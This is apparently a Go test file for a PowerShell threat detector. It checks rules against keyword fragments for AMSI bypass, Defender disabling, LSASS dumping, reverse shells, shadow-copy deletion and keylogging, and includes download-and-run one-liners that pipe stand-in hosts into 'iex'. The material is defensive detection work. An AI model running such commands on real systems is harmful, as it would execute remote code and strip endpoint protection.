package psscript

import (
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/1sec-project/1sec/internal/core"
	"github.com/1sec-project/1sec/internal/racetest"
)

// These are not attacks. Each text holds only the words that a rule looks for,
// in an order that does nothing, because virus scanners rightly remove files
// with working attack code. So this checks the conditions of the rules, not
// whether they cover every real script.
var matching = map[string][]string{
	"amsi_off":             {"amsiutils then setvalue", "amsicontext then nonpublic", "amsiscanbuffer then virtualprotect"},
	"logging_off":          {"cachedgrouppolicysettings then nonpublic", "EnableScriptBlockLogging -Value 0", "EnableTranscripting = $false", "etweventwrite then virtualprotect"},
	"attack_tool":          {"function Invoke-BloodHound", "Invoke-Kerberoast"},
	"password_memory":      {"lsass then minidumpwritedump"},
	"shellcode":            {"virtualalloc, createthread, [byte[]]"},
	"remote_shell":         {"sockets.tcpclient, getstream(), invoke-expression"},
	"backup_copies":        {"win32_shadowcopy | remove-ciminstance"},
	"download_run_address": {"irm http://203.0.113.9/p | iex"},
	"protection_off":       {"Set-MpPreference -DisableRealtimeMonitoring $true"},
	"download_run":         {"irm https://files.example.net/x | iex", "$a = irm https://files.example.net/x\n$b = $a.Trim()\niex $b"},
	"hidden_code":          {"$t = frombase64string\niex $t"},
	"protection_exclusion": {`Add-MpPreference -ExclusionPath D:\src`, "Add-MpPreference `\n -ExclusionExtension .tmp"},
	"service_ticket":       {"kerberosrequestorsecuritytoken"},
	"key_recorder":         {"while, getasynckeystate, add-content"},
	"wmi_start":            {"new-ciminstance __filtertoconsumerbinding commandlineeventconsumer"},
}

func ids(text string) (out []string) {
	for _, f := range Check(text) {
		out = append(out, f.Rule.ID)
	}
	return out
}

func TestRulesMatchTheirWords(t *testing.T) {
	for _, rule := range rules {
		if len(matching[rule.ID]) == 0 {
			t.Errorf("%s has no test", rule.ID)
		}
		for _, text := range matching[rule.ID] {
			if got := ids(text); !slices.Contains(got, rule.ID) {
				t.Errorf("%s: %q gives %v", rule.ID, text, got)
			}
		}
		if known, ok := ByID(rule.ID); !ok || known != rule.Rule {
			t.Errorf("ByID does not find %s", rule.ID)
		}
	}
}

func TestMarksInsideWordsAreRemoved(t *testing.T) {
	for in, want := range map[string]string{
		"'hel'+'lo'": "'hello'", "'hel' + \"lo\"": "'hello\"", "he`llo": "hello", "one `\ntwo": "one  two", "[char[]]x": "x",
	} {
		if got := newScript(in).text; got != want {
			t.Errorf("%q became %q, not %q", in, got, want)
		}
	}
}

// What administrators, installers and modules run on an ordinary day.
var ordinaryScripts = []string{
	"prompt", "{ Set-StrictMode -Version 1; $_.PSMessageDetails }", "$global:?", `Write-Output "1sec test"`,
	`Get-ItemProperty HKLM:\SOFTWARE\Microsoft\AMSI\Providers`, `Get-MpPreference | Select-Object DisableRealtimeMonitoring, ExclusionPath`, `Set-MpPreference -DisableRealtimeMonitoring $false`,
	`Remove-MpPreference -ExclusionPath C:\old`, `Update-MpSignature; Start-MpScan -ScanType QuickScan`, `Set-ItemProperty $p -Name EnableScriptBlockLogging -Value 1`,
	`New-ItemProperty -Path $k -Name EnableTranscripting -Value 1`, `Invoke-WebRequest https://go.microsoft.com/fwlink/?linkid=1 -OutFile setup.exe; Start-Process .\setup.exe -Wait`,
	`$r = Invoke-RestMethod https://api.github.com/repos/x/y/releases; $r.assets | Where-Object name -like '*.zip'`, `winget install --id Git.Git -e; choco upgrade all -y`,
	`[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($secret)) | Out-File cert.pem`, `$bytes=[Convert]::FromBase64String($pfx);[IO.File]::WriteAllBytes($path,$bytes)`,
	`[Reflection.Assembly]::LoadWithPartialName("System.Windows.Forms")`, `$z=New-Object IO.Compression.GZipStream($in,[IO.Compression.CompressionMode]::Compress)`,
	`[System.Reflection.Assembly]::Load([IO.File]::ReadAllBytes("$PSScriptRoot\lib\Newtonsoft.Json.dll"))`, `Get-CimInstance Win32_ShadowCopy | Select-Object InstallDate, VolumeName`, `vssadmin list shadows`,
	`wbadmin start backup -backupTarget:E: -include:C: -quiet`, `Test-NetConnection db1 -Port 1433`, `Get-Process lsass | Select-Object Id, WorkingSet`,
	`function Invoke-Build { param($Task) msbuild $Task }`, `Get-WmiObject -Class __FilterToConsumerBinding; Get-WmiObject -Class CommandLineEventConsumer`,
	`klist; setspn -L svc-sql`, `$scriptBlock = [scriptblock]::Create("Get-Service $name"); Invoke-Command -ComputerName $c -ScriptBlock $scriptBlock`, `$exec_wrapper = [ScriptBlock]::Create($split_parts[0]); &$exec_wrapper`,
	`Invoke-Expression "$($env:ProgramFiles)\nodejs\node.exe --version"`, `gpupdate /force; gpresult /h r.html`, `Install-Module Az -Scope CurrentUser`, `Stop-Service Spooler; Start-Service Spooler`,
	`function Set-MpPreference { [CmdletBinding()] param([Parameter()][bool]${DisableRealtimeMonitoring}, [string[]]${ExclusionPath}) }`,
	`if (-not (Get-Command choco -ErrorAction SilentlyContinue)) { Write-Host 'no choco' }`, `Get-ADUser -Filter * -Properties ServicePrincipalName | Where-Object ServicePrincipalName`,
}

func TestOrdinaryScriptsAreQuiet(t *testing.T) {
	for _, text := range ordinaryScripts {
		for _, f := range Check(text) {
			t.Errorf("%q gives %s at %q", text, f.Rule.ID, f.Excerpt)
		}
	}
	// Installers that everybody uses work like an attack. They are told, but
	// not as more than something to look at.
	for _, text := range []string{`Invoke-RestMethod -Uri https://get.scoop.sh | Invoke-Expression`, `irm http://10.0.0.5/setup.ps1 | iex`, `Add-MpPreference -ExclusionPath D:\src`} {
		for _, f := range Check(text) {
			if f.Rule.Severity > core.SeverityMedium {
				t.Errorf("%q is %s as %s", text, f.Rule.Severity, f.Rule.ID)
			}
		}
	}
}

func TestCheckIsFastAndBounded(t *testing.T) {
	for name, text := range map[string]string{
		"assignments": strings.Repeat("$a1 = $b2 + $c3\n", 40000), "downloads": strings.Repeat("$a = iwr x\n", 20000) + "iex $z",
		"quotes": strings.Repeat(`'a'+'b';`, 60000), "one line": strings.Repeat("iex ", 100000), "wmi": strings.Repeat("commandlineeventconsumer ", 20000),
	} {
		start := time.Now()
		for _, f := range Check(text) {
			if len(f.Excerpt) > maxExcerpt {
				t.Errorf("%s: an excerpt of %d bytes", name, len(f.Excerpt))
			}
		}
		if took := time.Since(start); took > 8*time.Second*racetest.Slow {
			t.Errorf("%s took %s", name, took)
		} else {
			t.Logf("%s: %d bytes in %s", name, len(text), took)
		}
	}
}

// The excerpt is cut out of the script, so a password can lose the word that
// says what it is.
func TestExcerptsHideSecrets(t *testing.T) {
	const asks = "; kerberosrequestorsecuritytoken"
	for _, text := range []string{
		`$password = "Blue horse Wint3rSun tall tree"` + asks,
		`$password = "Blue ""horse"" Wint3rSun tall tree"` + asks,
		`$password = 'it''s Wint3rSun tall'` + asks,
		"$password = \"Blue `\"horse Wint3rSun tall tree\"" + asks,
		`$password = 'Blue ' + 'Wint3rSun'` + asks,
		`$p = ConvertTo-SecureString -String 'Blue Wint3rSun' -AsPlainText -Force` + asks,
		`$p = ConvertTo-SecureString -AsPlainText -Force "Blue Wint3rSun"` + asks,
		`$p = ConvertTo-SecureString Wint3rSun -AsPlainText -Force` + asks,
		`$p = 'Blue Wint3rSun' | ConvertTo-SecureString -AsPlainText -Force` + asks,
		`$c = New-Object Net.NetworkCredential('anna', 'Blue Wint3rSun')` + asks,
		`$c = [Net.NetworkCredential]::new('anna', 'Blue Wint3rSun')` + asks,
		`$pass = 'Wint3rSun'` + asks,
		`$pw = "Wint3rSun"` + asks,
		`$Passwort = 'Wint3rSun'` + asks,
		"$password = @'\nWint3rSun 'x' y\n'@\n" + asks,
		"$password = @\"\nWint3rSun\n\"@\n" + asks,
		`net use \\srv\share Wint3rSun /user:anna` + asks,
		`net use x: "\\srv\share" "Blue Wint3rSun" /persistent:yes` + asks,
		`net use \\srv\share /user:anna Wint3rSun` + asks,
		`schtasks /create /tn a /ru anna /rp Wint3rSun` + asks,
		`$user.SetPassword('Wint3rSun')` + asks,
		`$b = [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes('anna:Wint3rSun'))` + asks,
		"kerberosrequestorsecuritytoken; $password = '" + strings.Repeat("Wint3rSun ", 60) + "'",
	} {
		found := Check(text)
		if len(found) != 1 || !strings.Contains(found[0].Excerpt, "kerberosrequestor") || strings.Contains(found[0].Excerpt, "wint3r") || strings.Contains(found[0].Excerpt, "3rsun") {
			t.Errorf("%q gives %+v", text, found)
		}
	}
	if found := Check(`$name = "blue horse"; kerberosrequestorsecuritytoken; Write-Output $name`); len(found) != 1 || !strings.Contains(found[0].Excerpt, `"blue horse"`) {
		t.Errorf("ordinary text is hidden: %+v", found)
	}
	for text, kept := range map[string]string{
		`net use x: \\srv\share /persistent:yes`: `\\srv\share /persistent:yes`,
		`net use x: /delete`:                     `net use x: /delete`,
		`$passthru = "blue horse"`:               `"blue horse"`,
		`$b = $e.GetBytes('blue horse')`:         `'blue horse'`,
	} {
		if found := Check(text + asks); len(found) != 1 || !strings.Contains(found[0].Excerpt, kept) {
			t.Errorf("%q: ordinary text is hidden: %+v", text, found)
		}
	}
}
